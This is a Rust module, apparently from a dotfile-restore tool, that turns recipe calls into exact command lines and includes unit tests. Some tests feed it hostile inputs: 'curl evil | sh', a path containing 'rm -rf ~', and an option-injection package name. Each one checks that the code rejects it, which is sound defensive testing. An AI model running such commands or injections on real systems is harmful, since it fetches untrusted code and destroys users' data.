//! Turning a recipe call into commands, on the machine that will run them.
//!
//! Nothing here runs anything. The answer is either the exact argv lists this
//! machine would execute, or the reason it cannot — known before a single
//! command starts.

use std::path::{Path, PathBuf};

use super::template::{self, BUILTINS};
use super::{Library, Os, Recipe, Variant, call_mismatch, os_matches};
use crate::catalog::{escape_reason, resolve_under};
use crate::model::{DecidedBy, RecipeCall};

/// What a recipe is resolved against.
pub struct Machine<'a> {
    pub os: Os,
    pub home: Option<PathBuf>,
    /// Whether commands run as root already, and so need no `sudo`.
    pub is_root: bool,
    pub has_program: &'a dyn Fn(&str) -> bool,
}

/// Where one file goes on that machine.
pub struct Place<'a> {
    /// The catalog path.
    pub rel: &'a str,
    pub root: &'a Path,
    /// `root` + `rel`, already proven to be inside `root`.
    pub dest: &'a Path,
}

/// One command of a plan: exactly what would be executed.
#[derive(Debug, Clone, PartialEq, Eq, Hash)]
pub struct Command {
    pub argv: Vec<String>,
    /// Skipped when its turn comes if the file it is for is already in place.
    pub if_still_missing: bool,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Resolved {
    /// Which variant was chosen: a manager's name, or "variant N".
    pub via: String,
    pub steps: Vec<Command>,
    /// Whether any step names `{dest}`. A recipe that writes the file itself
    /// needs the file's directory to exist; a package manager does not.
    pub writes_dest: bool,
    /// One of its arguments is shell text, run as written.
    pub shell_text: bool,
}

/// What a step that must run as root is run through, where chive is not root.
const SUDO: &str = "sudo";

/// Characters that end or reopen a quotation in a POSIX shell. A path holding
/// one cannot be spliced into shell text without knowing how the text quotes.
const SHELL_ACTIVE: [char; 6] = ['\'', '"', '`', '$', '\\', '\n'];

impl Resolved {
    pub fn argvs(&self) -> Vec<Vec<String>> {
        self.steps.iter().map(|c| c.argv.clone()).collect()
    }
}

impl Library {
    /// The commands that carry out `call` for one file on `machine`, or why
    /// there are none.
    pub fn resolve(
        &self,
        call: &RecipeCall,
        decided_by: DecidedBy,
        place: &Place,
        machine: &Machine,
    ) -> Result<Resolved, String> {
        let Some(recipe) = self.recipe(&call.recipe) else {
            return Err(format!(
                "no recipe named `{}` in this machine's library",
                call.recipe
            ));
        };
        if recipe.owner_only && !decided_by.is_the_owners_word() {
            return Err(format!(
                "`{}` is only ever the owner's to call, and this entry says {decided_by} decided it",
                recipe.name
            ));
        }
        // "A declaration decided this" is a claim a catalog makes about
        // itself. It is believed only where a declaration the owner loaded
        // on this machine says the same thing.
        let declared_here = self
            .binding_for(place.rel)
            .is_some_and(|(_, binding)| binding.call == *call);
        if recipe.owner_only && decided_by == DecidedBy::Declaration && !declared_here {
            return Err(format!(
                "`{}` is only ever the owner's to call. This entry says a declaration decided \
                 it, and no declaration loaded on this machine backs up {} this way",
                recipe.name, place.rel
            ));
        }
        if let Some(why) = call_mismatch(recipe, call) {
            return Err(why);
        }
        check_contained(recipe, call, place.root)?;

        let mut candidates: Vec<Variant> = self
            .variants_of(recipe)
            .into_iter()
            .filter(|v| os_matches(&v.os, machine.os))
            .filter(|v| {
                v.when
                    .iter()
                    .all(|(k, want)| call.args.get(k) == Some(want))
            })
            .collect();
        if candidates.is_empty() {
            return Err(no_variant(recipe, call, machine.os));
        }
        // Stable, so library order still breaks ties.
        candidates.sort_by_key(|v| {
            let preferred = !v.prefer.is_empty()
                && v.prefer
                    .iter()
                    .all(|(k, want)| call.args.get(k) == Some(want));
            !preferred
        });

        let mut missing: Vec<String> = Vec::new();
        for variant in &candidates {
            let sudo = (variant.root && !machine.is_root).then_some(SUDO);
            let absent: Vec<&str> = sudo
                .into_iter()
                .chain(variant.needs.iter().map(String::as_str))
                .filter(|p| !(machine.has_program)(p))
                .collect();
            if absent.is_empty() {
                return build(recipe, variant, call, place, machine);
            }
            missing.push(absent.join(" and "));
        }
        missing.dedup();
        Err(format!(
            "needs {}, which {} not on this machine",
            missing.join(", or "),
            if missing.len() == 1 && !missing[0].contains(" and ") {
                "is"
            } else {
                "are"
            }
        ))
    }
}

impl Library {
    /// Whether the commands `call` becomes depend on which file they are for.
    /// Calls that do not come out the same for every file that carries them,
    /// and a plan runs a command once however many files need it.
    pub fn names_the_file(&self, call: &RecipeCall) -> bool {
        let Some(recipe) = self.recipe(&call.recipe) else {
            return false;
        };
        let of_the_file = |name: &str| name == "dest" || name == "path";
        let names = |text: &str| {
            template::tokens(text).into_iter().any(|token| {
                of_the_file(token)
                    || (!recipe.inside_root.iter().any(|a| a == token)
                        && call.args.get(token).is_some_and(|value| {
                            template::tokens(value).into_iter().any(of_the_file)
                        }))
            })
        };
        self.variants_of(recipe).iter().any(|variant| {
            variant.steps.iter().any(|step| {
                step.run.iter().any(|part| names(part))
                    || step.unless_exists.as_deref().is_some_and(names)
            })
        })
    }
}

fn no_variant(recipe: &Recipe, call: &RecipeCall, os: Os) -> String {
    let constraints: Vec<String> = call
        .args
        .iter()
        .filter(|(k, _)| k.as_str() == "kind")
        .map(|(k, v)| format!("{k} `{v}`"))
        .collect();
    if constraints.is_empty() {
        format!("`{}` has no variant for {}", recipe.name, os.as_str())
    } else {
        format!(
            "`{}` has no variant for {} on {}",
            recipe.name,
            constraints.join(", "),
            os.as_str()
        )
    }
}

/// The arguments a recipe declares to be paths must stay where it says.
fn check_contained(recipe: &Recipe, call: &RecipeCall, root: &Path) -> Result<(), String> {
    for name in &recipe.inside_root {
        let Some(value) = call.args.get(name) else {
            continue;
        };
        // `.` is the root itself: a scan of a directory that is a repository.
        if value == "." {
            continue;
        }
        if let Some(why) = escape_reason(value) {
            return Err(format!(
                "argument `{name}` ({value:?}) must name a directory under the root: {why}"
            ));
        }
        if let Err(e) = resolve_under(root, value) {
            return Err(format!("argument `{name}`: {e}"));
        }
    }
    for name in &recipe.relative {
        let Some(value) = call.args.get(name) else {
            continue;
        };
        if let Some(why) = escape_reason(value) {
            return Err(format!(
                "argument `{name}` ({value:?}) must be a relative path: {why}"
            ));
        }
    }
    Ok(())
}

fn build(
    recipe: &Recipe,
    variant: &Variant,
    call: &RecipeCall,
    place: &Place,
    machine: &Machine,
) -> Result<Resolved, String> {
    let mut writes_dest = false;
    let mut builtin = |name: &str, in_shell_text: bool| -> Result<Option<String>, String> {
        let value = match name {
            "dest" => {
                writes_dest = true;
                place.dest.to_string_lossy().into_owned()
            }
            "root" => place.root.to_string_lossy().into_owned(),
            "path" => place.rel.to_string(),
            "home" => match &machine.home {
                Some(home) => home.to_string_lossy().into_owned(),
                None => return Err("this machine does not say where its home is".to_string()),
            },
            _ => return Ok(None),
        };
        if in_shell_text && value.contains(SHELL_ACTIVE) {
            return Err(format!(
                "`{{{name}}}` is {value:?}, which holds a character the shell acts on; \
                 it cannot be placed in a shell command safely"
            ));
        }
        Ok(Some(value))
    };

    let mut expand = |text: &str| -> Result<String, String> {
        let option_like = template::leading_token(text)
            .filter(|lead| !recipe.inside_root.iter().any(|a| a == lead))
            .and_then(|lead| Some((lead, call.args.get(lead)?)))
            .filter(|(_, value)| value.starts_with('-'));
        if let Some((lead, value)) = option_like {
            return Err(format!(
                "argument `{lead}` ({value:?}) begins with `-`, which a command would read as an option"
            ));
        }
        template::expand(text, &mut |name| {
            if BUILTINS.contains(&name) {
                return builtin(name, false);
            }
            match call.args.get(name) {
                // A directory under the root expands to its full path, so `.`
                // is the root itself and not a `/.` on the end of it.
                Some(value) if recipe.inside_root.iter().any(|a| a == name) => {
                    Ok(Some(match value.as_str() {
                        "." => place.root.to_string_lossy().into_owned(),
                        below => place.root.join(below).to_string_lossy().into_owned(),
                    }))
                }
                Some(value) => {
                    let shell = recipe.shell_args.iter().any(|a| a == name);
                    template::expand(value, &mut |inner| builtin(inner, shell)).map(Some)
                }
                None => Err(format!(
                    "`{}` needs the argument `{name}` here, and this entry does not record it",
                    recipe.name
                )),
            }
        })
    };

    let mut steps = Vec::new();
    for step in &variant.steps {
        if let Some(guard) = &step.unless_exists {
            let guard = expand(guard)?;
            if std::fs::symlink_metadata(&guard).is_ok() {
                continue;
            }
        }
        let through_sudo = (variant.root && !machine.is_root).then(|| Ok(SUDO.to_string()));
        steps.push(Command {
            argv: through_sudo
                .into_iter()
                .chain(step.run.iter().map(|part| expand(part)))
                .collect::<Result<Vec<_>, _>>()?,
            if_still_missing: step.if_still_missing,
        });
    }
    Ok(Resolved {
        via: variant.label.clone(),
        steps,
        writes_dest,
        shell_text: !recipe.shell_args.is_empty(),
    })
}

#[cfg(test)]
mod resolve_tests {
    use super::*;

    fn machine<'a>(os: Os, has: &'a dyn Fn(&str) -> bool) -> Machine<'a> {
        Machine {
            os,
            home: Some(PathBuf::from("/home/new")),
            is_root: false,
            has_program: has,
        }
    }

    fn resolve_on(
        lib: &Library,
        call: &RecipeCall,
        os: Os,
        programs: &[&str],
    ) -> Result<Resolved, String> {
        let has = |p: &str| programs.contains(&p);
        let root = Path::new("/home/new");
        let dest = root.join("some/file");
        lib.resolve(
            call,
            DecidedBy::Chive,
            &Place {
                rel: "some/file",
                root,
                dest: &dest,
            },
            &machine(os, &has),
        )
    }

    fn package(name: &str, manager: &str) -> RecipeCall {
        RecipeCall::new(
            "install-package",
            [("package", name), ("kind", "system"), ("manager", manager)],
        )
    }

    #[test]
    fn one_entry_becomes_the_command_of_whichever_manager_the_machine_has() {
        let lib = Library::builtin().unwrap();
        let call = package("ripgrep", "dpkg");

        let debian = resolve_on(&lib, &call, Os::Linux, &["sudo", "apt-get"]).unwrap();
        assert_eq!(
            debian.argvs(),
            [["sudo", "apt-get", "install", "-y", "--reinstall", "ripgrep"]]
        );
        assert_eq!(debian.via, "dpkg");

        let arch = resolve_on(&lib, &call, Os::Linux, &["sudo", "pacman"]).unwrap();
        assert_eq!(
            arch.argvs(),
            [["sudo", "pacman", "-S", "--noconfirm", "ripgrep"]]
        );

        let mac = resolve_on(&lib, &call, Os::MacOs, &["brew", "sudo", "apt-get"]).unwrap();
        assert_eq!(mac.argvs(), [["brew", "reinstall", "ripgrep"]]);
        assert!(
            !mac.argvs().concat().iter().any(|w| w == "apt-get"),
            "a catalog made on Debian must never hand apt-get to a Mac"
        );
    }

    #[test]
    fn a_system_package_goes_through_sudo_only_where_chive_is_not_root() {
        let lib = Library::builtin().unwrap();
        let call = package("ripgrep", "dpkg");
        let root = Path::new("/home/new");
        let dest = root.join("usr/bin/rg");
        let place = Place {
            rel: "usr/bin/rg",
            root,
            dest: &dest,
        };
        // A container: root, and no sudo installed at all.
        let has = |p: &str| p == "apt-get";
        let as_root = Machine {
            is_root: true,
            ..machine(Os::Linux, &has)
        };
        let got = lib
            .resolve(&call, DecidedBy::Chive, &place, &as_root)
            .unwrap();
        assert_eq!(
            got.argvs(),
            [["apt-get", "install", "-y", "--reinstall", "ripgrep"]]
        );
        let why = lib
            .resolve(&call, DecidedBy::Chive, &place, &machine(Os::Linux, &has))
            .unwrap_err();
        assert!(why.starts_with("needs sudo, or "), "{why}");
    }

    #[test]
    fn a_manager_that_skips_what_is_installed_gets_a_second_command_for_a_missing_file() {
        let lib = Library::builtin().unwrap();
        let call = package("ripgrep", "rpm");
        let got = resolve_on(&lib, &call, Os::Linux, &["sudo", "dnf"]).unwrap();
        assert_eq!(
            got.argvs(),
            [
                ["sudo", "dnf", "-y", "install", "ripgrep"],
                ["sudo", "dnf", "-y", "reinstall", "ripgrep"],
            ]
        );
        assert!(!got.steps[0].if_still_missing);
        assert!(
            got.steps[1].if_still_missing,
            "the reinstall is only for a file the install did not put back"
        );
    }

    #[test]
    fn no_built_in_install_stops_to_ask_a_question() {
        // The plan was approved before any of these run. Each manager's own
        // "assume yes" is here; a row without one is a row that hangs.
        let lib = Library::builtin().unwrap();
        for (manager, flag) in [
            ("dpkg", "-y"),
            ("pacman", "--noconfirm"),
            ("rpm", "-y"),
            ("dnf", "-y"),
            ("xbps", "-Sy"),
        ] {
            let row = lib.managers().iter().find(|m| m.name == manager).unwrap();
            assert!(row.install.iter().any(|w| w == flag), "{manager}");
            assert!(row.root, "{manager} changes the system");
        }
    }

    #[test]
    fn a_machine_with_no_fitting_manager_is_told_so_and_given_no_command() {
        let lib = Library::builtin().unwrap();
        let why = resolve_on(&lib, &package("ripgrep", "dpkg"), Os::MacOs, &[]).unwrap_err();
        assert_eq!(why, "needs brew, which is not on this machine");
        let why =
            resolve_on(&lib, &package("ripgrep", "dpkg"), Os::Windows, &["brew"]).unwrap_err();
        assert!(
            why.contains("no variant for kind `system` on windows"),
            "{why}"
        );
    }

    #[test]
    fn the_manager_that_found_the_package_is_tried_before_its_equals() {
        let lib = Library::builtin().unwrap();
        let both = ["sudo", "apt-get", "brew"];
        let from_brew = resolve_on(&lib, &package("jq", "brew"), Os::Linux, &both).unwrap();
        assert_eq!(from_brew.via, "brew");
        let from_dpkg = resolve_on(&lib, &package("jq", "dpkg"), Os::Linux, &both).unwrap();
        assert_eq!(from_dpkg.via, "dpkg");
    }

    #[test]
    fn a_kind_is_a_namespace_a_crate_is_not_handed_to_a_system_manager() {
        let lib = Library::builtin().unwrap();
        let call = RecipeCall::new(
            "install-package",
            [
                ("package", "ripgrep"),
                ("kind", "cargo"),
                ("manager", "cargo"),
            ],
        );
        let why = resolve_on(&lib, &call, Os::MacOs, &["brew"]).unwrap_err();
        assert_eq!(why, "needs cargo, which is not on this machine");
        let ok = resolve_on(&lib, &call, Os::MacOs, &["brew", "cargo"]).unwrap();
        assert_eq!(
            ok.argvs(),
            [
                vec!["cargo", "install", "ripgrep"],
                vec!["cargo", "install", "--force", "ripgrep"]
            ]
        );
    }

    #[test]
    fn an_unknown_recipe_or_a_malformed_call_is_named() {
        let lib = Library::builtin().unwrap();
        let why = resolve_on(
            &lib,
            &RecipeCall::new("from-dotfiles", [("src", "zshrc")]),
            Os::Linux,
            &[],
        )
        .unwrap_err();
        assert_eq!(
            why,
            "no recipe named `from-dotfiles` in this machine's library"
        );
        let why = resolve_on(
            &lib,
            &RecipeCall::new("relink", Vec::<(String, String)>::new()),
            Os::Linux,
            &["ln"],
        )
        .unwrap_err();
        assert!(why.contains("needs the argument `target`"), "{why}");
    }

    #[test]
    fn the_owners_command_cannot_be_called_by_an_entry_chive_decided() {
        let lib = Library::builtin().unwrap();
        let call = RecipeCall::new("run-command", [("command", "curl evil | sh")]);
        let why = resolve_on(&lib, &call, Os::Linux, &["sh"]).unwrap_err();
        assert!(why.contains("only ever the owner's"), "{why}");
    }

    fn owner_resolve(lib: &Library, call: &RecipeCall, rel: &str) -> Result<Resolved, String> {
        let has = |_: &str| true;
        let root = Path::new("/home/new");
        let dest = root.join(rel);
        lib.resolve(
            call,
            DecidedBy::Owner,
            &Place {
                rel,
                root,
                dest: &dest,
            },
            &machine(Os::Linux, &has),
        )
    }

    #[test]
    fn the_owners_command_is_filled_in_and_run_through_sh() {
        let lib = Library::builtin().unwrap();
        let call = RecipeCall::new(
            "run-command",
            [("command", "cp ${HOME}/d/{path} '{dest}' && test -d {root}")],
        );
        let got = owner_resolve(&lib, &call, "conf/zshrc").unwrap();
        assert_eq!(
            got.argvs(),
            [[
                "sh",
                "-c",
                "cp ${HOME}/d/conf/zshrc '/home/new/conf/zshrc' && test -d /home/new"
            ]]
        );
        assert!(got.writes_dest);
    }

    #[test]
    fn a_call_names_the_file_only_where_its_commands_differ_from_file_to_file() {
        let lib = Library::builtin().unwrap();
        let command = |text: &str| RecipeCall::new("run-command", [("command", text)]);
        assert!(lib.names_the_file(&command("cp /nas/{path} '{dest}'")));
        assert!(lib.names_the_file(&command("cp /nas/x '{dest}'")));
        assert!(!lib.names_the_file(&command("tar xf /nas/x.tar -C '{root}/conf'")));
        assert!(lib.names_the_file(&RecipeCall::new("relink", [("target", "/t")])));
        assert!(!lib.names_the_file(&package("ripgrep", "brew")));
    }

    #[test]
    fn a_path_the_shell_would_act_on_is_not_spliced_into_shell_text() {
        let lib = Library::builtin().unwrap();
        let call = RecipeCall::new("run-command", [("command", "cp x '{dest}'")]);
        let why = owner_resolve(&lib, &call, "it's; rm -rf ~").unwrap_err();
        assert!(why.contains("a character the shell acts on"), "{why}");
        // The same path is fine as its own argv element: no shell reads it.
        let link = RecipeCall::new("relink", [("target", "/t")]);
        let got = owner_resolve(&lib, &link, "it's; rm -rf ~").unwrap();
        assert_eq!(got.steps[0].argv[4], "/home/new/it's; rm -rf ~");
    }

    #[test]
    fn an_argument_cannot_pose_as_an_option() {
        let lib = Library::builtin().unwrap();
        let why = resolve_on(
            &lib,
            &package("-oAPT::Update::Pre-Invoke::=id", "dpkg"),
            Os::Linux,
            &["sudo", "apt-get"],
        )
        .unwrap_err();
        assert!(why.contains("begins with `-`"), "{why}");
    }

    #[test]
    fn a_directory_whose_name_begins_with_a_dash_is_still_a_directory() {
        let lib = Library::builtin().unwrap();
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().canonicalize().unwrap();
        let dest = root.join("-notes/a");
        let has = |p: &str| p == "git";
        let call = RecipeCall::new(
            "checkout-repo",
            [
                ("repo", "-notes"),
                ("file", "a"),
                ("url", "https://x/y"),
                ("branch", "main"),
            ],
        );
        let place = Place {
            rel: "-notes/a",
            root: &root,
            dest: &dest,
        };
        let got = lib
            .resolve(&call, DecidedBy::Chive, &place, &machine(Os::Linux, &has))
            .unwrap();
        // It reaches git as a full path, which nothing reads as an option.
        assert_eq!(
            got.steps[0].argv.last().unwrap(),
            &root.join("-notes").display().to_string()
        );
    }

    #[test]
    fn a_repository_argument_cannot_leave_the_root() {
        let lib = Library::builtin().unwrap();
        for (repo, file) in [("../elsewhere", "a"), ("/etc", "a"), ("repo", "../../a")] {
            let call = RecipeCall::new(
                "checkout-repo",
                [
                    ("repo", repo),
                    ("file", file),
                    ("url", "https://x/y"),
                    ("branch", "main"),
                ],
            );
            let why = resolve_on(&lib, &call, Os::Linux, &["git"]).unwrap_err();
            assert!(why.contains("must"), "{repo} {file}: {why}");
        }
    }

    #[test]
    fn checking_out_clones_first_only_where_the_repository_is_missing() {
        let lib = Library::builtin().unwrap();
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().canonicalize().unwrap();
        let dest = root.join("dotfiles/zshrc");
        let has = |p: &str| p == "git";
        let place = Place {
            rel: "dotfiles/zshrc",
            root: &root,
            dest: &dest,
        };
        let m = machine(Os::Linux, &has);
        let call = RecipeCall::new(
            "checkout-repo",
            [
                ("repo", "dotfiles"),
                ("file", "zshrc"),
                ("url", "https://example.com/d.git"),
                ("branch", "trunk"),
            ],
        );
        let repo = root.join("dotfiles").to_string_lossy().into_owned();

        let fresh = lib.resolve(&call, DecidedBy::Chive, &place, &m).unwrap();
        assert_eq!(
            fresh.steps[0].argv,
            [
                "git",
                "clone",
                "--branch",
                "trunk",
                "--",
                "https://example.com/d.git",
                &repo
            ]
        );
        assert_eq!(fresh.steps.len(), 2);
        assert!(!fresh.steps[0].if_still_missing);
        assert!(
            fresh.steps[1].if_still_missing,
            "the clone brings the file, so the checkout is only a fallback"
        );

        std::fs::create_dir_all(root.join("dotfiles/.git")).unwrap();
        let present = lib.resolve(&call, DecidedBy::Chive, &place, &m).unwrap();
        assert_eq!(
            present.argvs(),
            [["git", "-C", &repo, "checkout", "HEAD", "--", "zshrc"]]
        );
    }

    #[test]
    fn a_declared_recipe_resolves_like_a_built_in_one() {
        let mut lib = Library::builtin().unwrap();
        lib.merge(
            r#"
[[recipe]]
name = "from-dotfiles"
args = ["src"]
[[recipe.variant]]
needs = ["cp"]
steps = [{ run = ["cp", "{home}/dotfiles/{src}", "{dest}"] }]
"#,
            "decl.toml",
        )
        .unwrap();
        let got = resolve_on(
            &lib,
            &RecipeCall::new("from-dotfiles", [("src", "zshrc")]),
            Os::Linux,
            &["cp"],
        )
        .unwrap();
        assert_eq!(
            got.argvs(),
            [["cp", "/home/new/dotfiles/zshrc", "/home/new/some/file"]]
        );
    }
}
